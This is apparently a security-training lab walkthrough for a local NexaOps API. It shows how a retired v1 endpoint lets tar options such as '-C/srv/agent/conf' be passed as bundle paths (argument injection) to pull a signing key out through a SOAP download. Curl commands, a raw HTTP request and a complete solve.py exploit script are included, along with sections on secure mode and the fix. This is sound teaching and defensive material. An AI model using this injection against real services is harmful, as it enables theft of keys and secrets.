# Walkthrough — Automation API: a configuration bundle from the retired v1

**Account:** `marcus.chen` (Operator) · **APIs:** REST `http://127.0.0.1:8480/api/v2` (and the retired `/api/v1`),
SOAP `http://127.0.0.1:8480/soap/ConfigBundles?wsdl` · **Worker:** `bundle-api-01` (Debian, GNU tar 1.35 started
from an argument vector — no shell)

**Insane — the chain:**

| Step | Through | Needs | Gives |
|---|---|---|---|
| 1. Build the `agent` preset bundle | REST v2 `POST /api/v2/config/bundles` | your API key | a bundle id (`CB-1001`) |
| 2. Download it, read `agent.yaml` | SOAP `ConfigBundles.FetchBundle` (another API) | the bundle id | where the signing key lives |
| 3. Find the retired v1 endpoint | `/api/openapi.json` → `/api/v1/openapi.json` | — | `POST /v1/config/bundles` with free `paths` |
| 4. Build a bundle with tar options as paths | REST v1 `POST /api/v1/config/bundles` (the key step) | the key's folder and name | a new bundle id |
| 5. Download it | SOAP `ConfigBundles.FetchBundle` | that bundle id | the signing key |

Techniques: **argument injection** (a "path" that is a tar option) and **output redirection** (the application's
own bundle carries what tar was made to read).

## 1. Get a key and build a bundle

1. Sign in to NexaOps as `marcus.chen`, open **Developers** and copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. The reference (`/api/openapi.json`, tag *Configuration*) builds bundles from presets only:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"preset": "agent"}' $NX/api/v2/config/bundles
   ```

   ```json
   {"id": "CB-1001", "files": ["nexaops-agent/agent.yaml"], "config_root": "/srv/agent/etc",
    "download": "Legacy ConfigBundles service (SOAP): FetchBundle(bundleId) — /soap/ConfigBundles?wsdl", ...}
   ```

   Anything but a preset name is refused by the schema (`body.paths is not allowed`).

## 2. Download it through the legacy service

3. The WSDL (`/soap/ConfigBundles?wsdl`) has `ListBundles` and `FetchBundle(bundleId)`, which returns the bundle
   as `xsd:base64Binary`. Save as `fetch.xml` (your key as the password):

   ```xml
   <s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:configbundles:v1"
       xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
     <s:Header><wsse:Security><wsse:UsernameToken>
       <wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password>
     </wsse:UsernameToken></wsse:Security></s:Header>
     <s:Body><t:FetchBundle><bundleId>CB-1001</bundleId></t:FetchBundle></s:Body>
   </s:Envelope>
   ```

   ```bash
   curl -s $NX/soap/ConfigBundles --data-binary @fetch.xml -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:agent:configbundles:v1/FetchBundle"' \
     | sed -n 's:.*<content>\(.*\)</content>.*:\1:p' | base64 -d | tar -xzO
   ```

   The agent's own configuration:

   ```yaml
   config_root: /srv/agent/etc
   bundles:
     signing: hmac-sha256
     signing_key_file: /srv/agent/conf/bundle-signing.key
   ```

   The key is outside the configuration root, so no preset includes it.

## 3. Find the way in: the retired v1

4. The v2 reference's description ends: "Version 1 of this API was retired on 2025-06-30; its reference stays at
   /api/v1/openapi.json". That document still lists `POST /v1/config/bundles`, *deprecated*, with a body of
   free `paths` "relative to the configuration root". And it still answers:

   ```bash
   curl -si -H "X-API-Key: $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"paths": ["nginx/sites", "haproxy/haproxy.cfg"]}' $NX/api/v1/config/bundles
   ```

   `201 Created`, `Deprecation: true`, a new bundle.

5. Probe its check:

   | paths | answer |
   |---|---|
   | `["/srv/agent/conf/bundle-signing.key"]` | `400` `Paths must be relative to the configuration root and may not contain '..'` |
   | `["../conf/bundle-signing.key"]` | the same |
   | `["nginx/nope.conf"]` | `The bundle could not be built: tar: nginx/nope.conf: Cannot stat: No such file or directory …` |

   The last one shows who reads the paths: `tar`. Each path is one argument of tar's argument vector.

## 4. The key step: a path that is an option

6. An argument that starts with a dash is an option to tar. `-C DIR` makes tar read the following paths from
   `DIR` — and written as one argument, `-C/srv/agent/conf`, it neither starts with `/` nor contains `..`:

   ```bash
   curl -s -H "X-API-Key: $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"paths": ["-C/srv/agent/conf", "bundle-signing.key"]}' $NX/api/v1/config/bundles
   ```

   ```json
   {"id": "CB-1003", "files": ["bundle-signing.key"], "source": "v1:paths", ...}
   ```

   (`--directory=/srv/agent/conf` works the same way.)

## 5. Collect the result

7. Fetch the new bundle with `fetch.xml` (bundle id `CB-1003`) and unpack it as in step 3:

   ```text
   bsk-3f0c9e...
   ```

   That is the bundle signing key of `bundle-api-01`.

The key step as raw HTTP:

```http
POST /api/v1/config/bundles HTTP/1.1
Host: 127.0.0.1:8480
X-API-Key: nxo_live_...
Content-Type: application/json

{"paths": ["-C/srv/agent/conf", "bundle-signing.key"]}
```

## Why it works

The worker runs `["tar", "-czf", "bundles/CB-1003.tar.gz", "-C", "etc", "-C/srv/agent/conf",
"bundle-signing.key"]`. No shell is involved, so quotes and separators would change nothing — but the v1 check
only looked for the two path tricks its authors knew, an absolute path and `..`. `-C<dir>` is neither: it is an
option, and tar's options are as powerful as its paths. The archive tar then writes is served back by the
application itself, through a channel (SOAP `FetchBundle`) that never checks what a bundle contains.

## How completion is detected

The signing key is rotated on every reset and kept outside the configuration tree. The worker marks the lab solved
when one of its `FetchBundle` replies, in vulnerable mode, carries a bundle that contains the current key.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. Presets and v1 paths such as `["nginx/sites", "haproxy/haproxy.cfg"]` still work.
3. `["-C/srv/agent/conf", "bundle-signing.key"]` now gets `400`: `Unknown configuration path '-C/srv/agent/conf':
   give paths under the configuration root, such as nginx or haproxy/haproxy.cfg.`

## Why the fix works

```python
if not SAFE_PATH_RE.fullmatch(path) or not (root / path).resolve().is_relative_to(root) or not (root / path).exists():
    raise UserError(...)
return _build(ctx, paths, "v1:paths", end_of_options=True)     # tar … -C etc -- PATHS
```

A path is accepted only if it is a real file or folder inside the configuration root (which also refuses a leading
dash), and `--` tells tar that everything after it is a path, never an option.

## Solution script

`solve.py` (in this lab's folder) runs the whole chain with the Python standard library:
`python3 solve.py --url http://127.0.0.1:8480`. It stops with exit status 1 as soon as a step is refused — for
example against the secure build.

```python
#!/usr/bin/env python3
"""Lab 46 solution: a configuration bundle from the retired v1 (argument injection, then the SOAP download).

Signs in as marcus.chen and copies the API key from My account, then:
  1. REST v2: builds the "agent" preset bundle;
  2. SOAP ConfigBundles FetchBundle: downloads it and reads where the signing key lives;
  3. REST v1 (retired, still answered): builds a bundle whose "paths" are tar options (-C<dir>) plus the key file;
  4. SOAP FetchBundle again: unpacks the bundle and prints the signing key.
Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import base64
import http.cookiejar
import io
import json
import os
import re
import sys
import tarfile
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:configbundles:v1"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def api(self, method, path, body=None):
        request = urllib.request.Request(f"{self.url}{path}", method=method,
                                         data=None if body is None else json.dumps(body).encode(),
                                         headers={"Authorization": f"Bearer {self.key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read() or b"{}")

    def fetch_bundle(self, bundle_id):
        """SOAP 1.1 ConfigBundles.FetchBundle: the bundle's files, unpacked."""
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{NS}" '
                    f'xmlns:wsse="{WSSE}"><s:Header><wsse:Security><wsse:UsernameToken>'
                    f"<wsse:Username>{USER}</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password>"
                    f"</wsse:UsernameToken></wsse:Security></s:Header><s:Body><t:FetchBundle>"
                    f"<bundleId>{escape(bundle_id)}</bundleId></t:FetchBundle></s:Body></s:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/ConfigBundles", data=envelope.encode(),
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/FetchBundle"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                text = response.read().decode()
        except urllib.error.HTTPError as exc:
            fail(f"FetchBundle({bundle_id}) failed: {exc.read().decode()[:300]}")
        content = re.search(r"<content>([A-Za-z0-9+/=]*)</content>", text)
        if not content:
            fail(f"FetchBundle({bundle_id}) returned no content")
        with tarfile.open(fileobj=io.BytesIO(base64.b64decode(content.group(1))), mode="r:gz") as tar:
            return {m.name: tar.extractfile(m).read().decode() for m in tar.getmembers() if m.isfile()}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    # 1. v2: a preset bundle of the agent's own configuration.
    status, bundle = nx.api("POST", "/api/v2/config/bundles", {"preset": "agent"})
    if status != 201:
        fail(f"could not build the agent preset: {status} {bundle}")
    print(f"[+] v2 bundle {bundle['id']} ({', '.join(bundle['files'])}), collected from {bundle['config_root']}")

    # 2. SOAP: download it; the agent configuration says where the signing key is kept.
    agent_yaml = nx.fetch_bundle(bundle["id"]).get("nexaops-agent/agent.yaml", "")
    match = re.search(r"signing_key_file:\s*(\S+)", agent_yaml)
    if not match:
        fail("the agent configuration does not name the signing key file")
    key_dir, key_name = match.group(1).rsplit("/", 1)
    print(f"[+] signing key file: {match.group(1)} (outside {bundle['config_root']})")

    # 3. The retired v1 endpoint (documented in /api/v1/openapi.json) takes free paths; tar reads "-C<dir>" as an
    #    option. Neither element starts with "/" nor contains "..".
    spec = nx.api("GET", "/api/v1/openapi.json")[1]
    if "/v1/config/bundles" not in spec.get("paths", {}):
        fail("the v1 reference does not list /v1/config/bundles")
    paths = [f"-C{key_dir}", key_name]
    status, stolen = nx.api("POST", "/api/v1/config/bundles", {"paths": paths})
    if status != 201:
        fail(f"v1 refused the paths {paths}: {status} {stolen.get('error', {}).get('message')}")
    print(f"[+] v1 bundle {stolen['id']} with paths {paths}: {', '.join(stolen['files'])}")

    # 4. SOAP: download the second bundle — it holds the signing key.
    files = nx.fetch_bundle(stolen["id"])
    key = files.get(key_name, "").strip()
    if not key:
        fail("the bundle does not contain the key file")
    print(f"[+] bundle signing key of bundle-api-01: {key}")


if __name__ == "__main__":
    main()
```
